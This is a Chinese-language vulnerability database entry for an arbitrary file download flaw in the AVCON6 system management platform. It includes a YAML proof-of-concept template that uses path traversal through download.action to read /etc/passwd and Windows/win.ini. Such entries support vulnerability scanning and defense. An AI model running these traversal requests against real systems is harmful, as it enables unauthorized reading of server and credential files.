---
title: 'avcon6-download.action-download-file-read: AVCON6 系统管理平台 download.action 任意文件下载漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: AVCON6 系统管理平台
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/avcon6-download.action-download-file-read.yaml
biupoc_url: https://poc.biu.life/ti/1BjqT7UzuefxRDYT8oE9n0bdyZfd-Dd6v4IARvr3eQruVpadNuCgBAUSNfXNVLLBktwiol3UuAshHL6mc6R7ML9eJBLDf3ZDNrQP7TyzmlWx9b1VfstWgUePkiaJvCX49v69P5BMev_lzbhGqkQ_y2jV-xmi
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/AVCON6-%E7%B3%BB%E7%BB%9F%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0-download.action-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.md
- https://github.com/zan8in/wy876-POC/blob/main/AVCON/AVCON-%E7%B3%BB%E7%BB%9F%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0download.action%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://qkl.seebug.org/vuldb/ssvid-92578
- https://zhuanlan.zhihu.com/p/626215120
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/AVCON6-%E7%B3%BB%E7%BB%9F%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0-org_execl_download.action-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.md
---

# avcon6-download.action-download-file-read: AVCON6 系统管理平台 download.action 任意文件下载漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/1BjqT7UzuefxRDYT8oE9n0bdyZfd-Dd6v4IARvr3eQruVpadNuCgBAUSNfXNVLLBktwiol3UuAshHL6mc6R7ML9eJBLDf3ZDNrQP7TyzmlWx9b1VfstWgUePkiaJvCX49v69P5BMev_lzbhGqkQ_y2jV-xmi) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：AVCON6 系统管理平台
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

AVCON6 系统管理平台 download.action 存在任意文件下载漏洞，攻击者通过漏洞可以下载服务器任意文件 app="AVCON-6"

## PoC

```yaml
id: avcon6-download.action-download-file-read

info:
  name: AVCON6 系统管理平台 download.action 任意文件下载漏洞
  author: daffainfo
  severity: high
  verified: false
  description: |-
    AVCON6 系统管理平台 download.action 存在任意文件下载漏洞，攻击者通过漏洞可以下载服务器任意文件 app="AVCON-6"
  reference:
    - https://github.com/Threekiii/Awesome-POC/blob/master/Web%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/AVCON6%20%E7%B3%BB%E7%BB%9F%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0%20download.action%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.md
  tags: avcon6,download,fileread
  created: 2023/12/29

rules:
  linux0:
    request:
      method: GET
      path: /download.action?filename=../../../../../../etc/passwd
    expression: response.status == 200 && "root:.*?:[0-9]*:[0-9]*:".bmatches(response.body)
  windows0:
    request:
      method: GET
      path: /download.action?filename=../../../../../../Windows/win.ini
    expression: response.status == 200 && response.body.bcontains(b"bit app support") && response.body.bcontains(b"fonts") && response.body.bcontains(b"extensions")
expression: linux0() || windows0()
```

独立文件：[`pocs/2025/2025_avcon6-download-action-download-file-read-avcon6-系统管理平台-download-action-任意文件下载漏洞.yaml`](../../pocs/2025/2025_avcon6-download-action-download-file-read-avcon6-系统管理平台-download-action-任意文件下载漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/avcon6-download.action-download-file-read.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/AVCON6-%E7%B3%BB%E7%BB%9F%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0-download.action-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.md
- https://github.com/zan8in/wy876-POC/blob/main/AVCON/AVCON-%E7%B3%BB%E7%BB%9F%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0download.action%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://qkl.seebug.org/vuldb/ssvid-92578
- https://zhuanlan.zhihu.com/p/626215120
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/AVCON6-%E7%B3%BB%E7%BB%9F%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0-org_execl_download.action-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.md
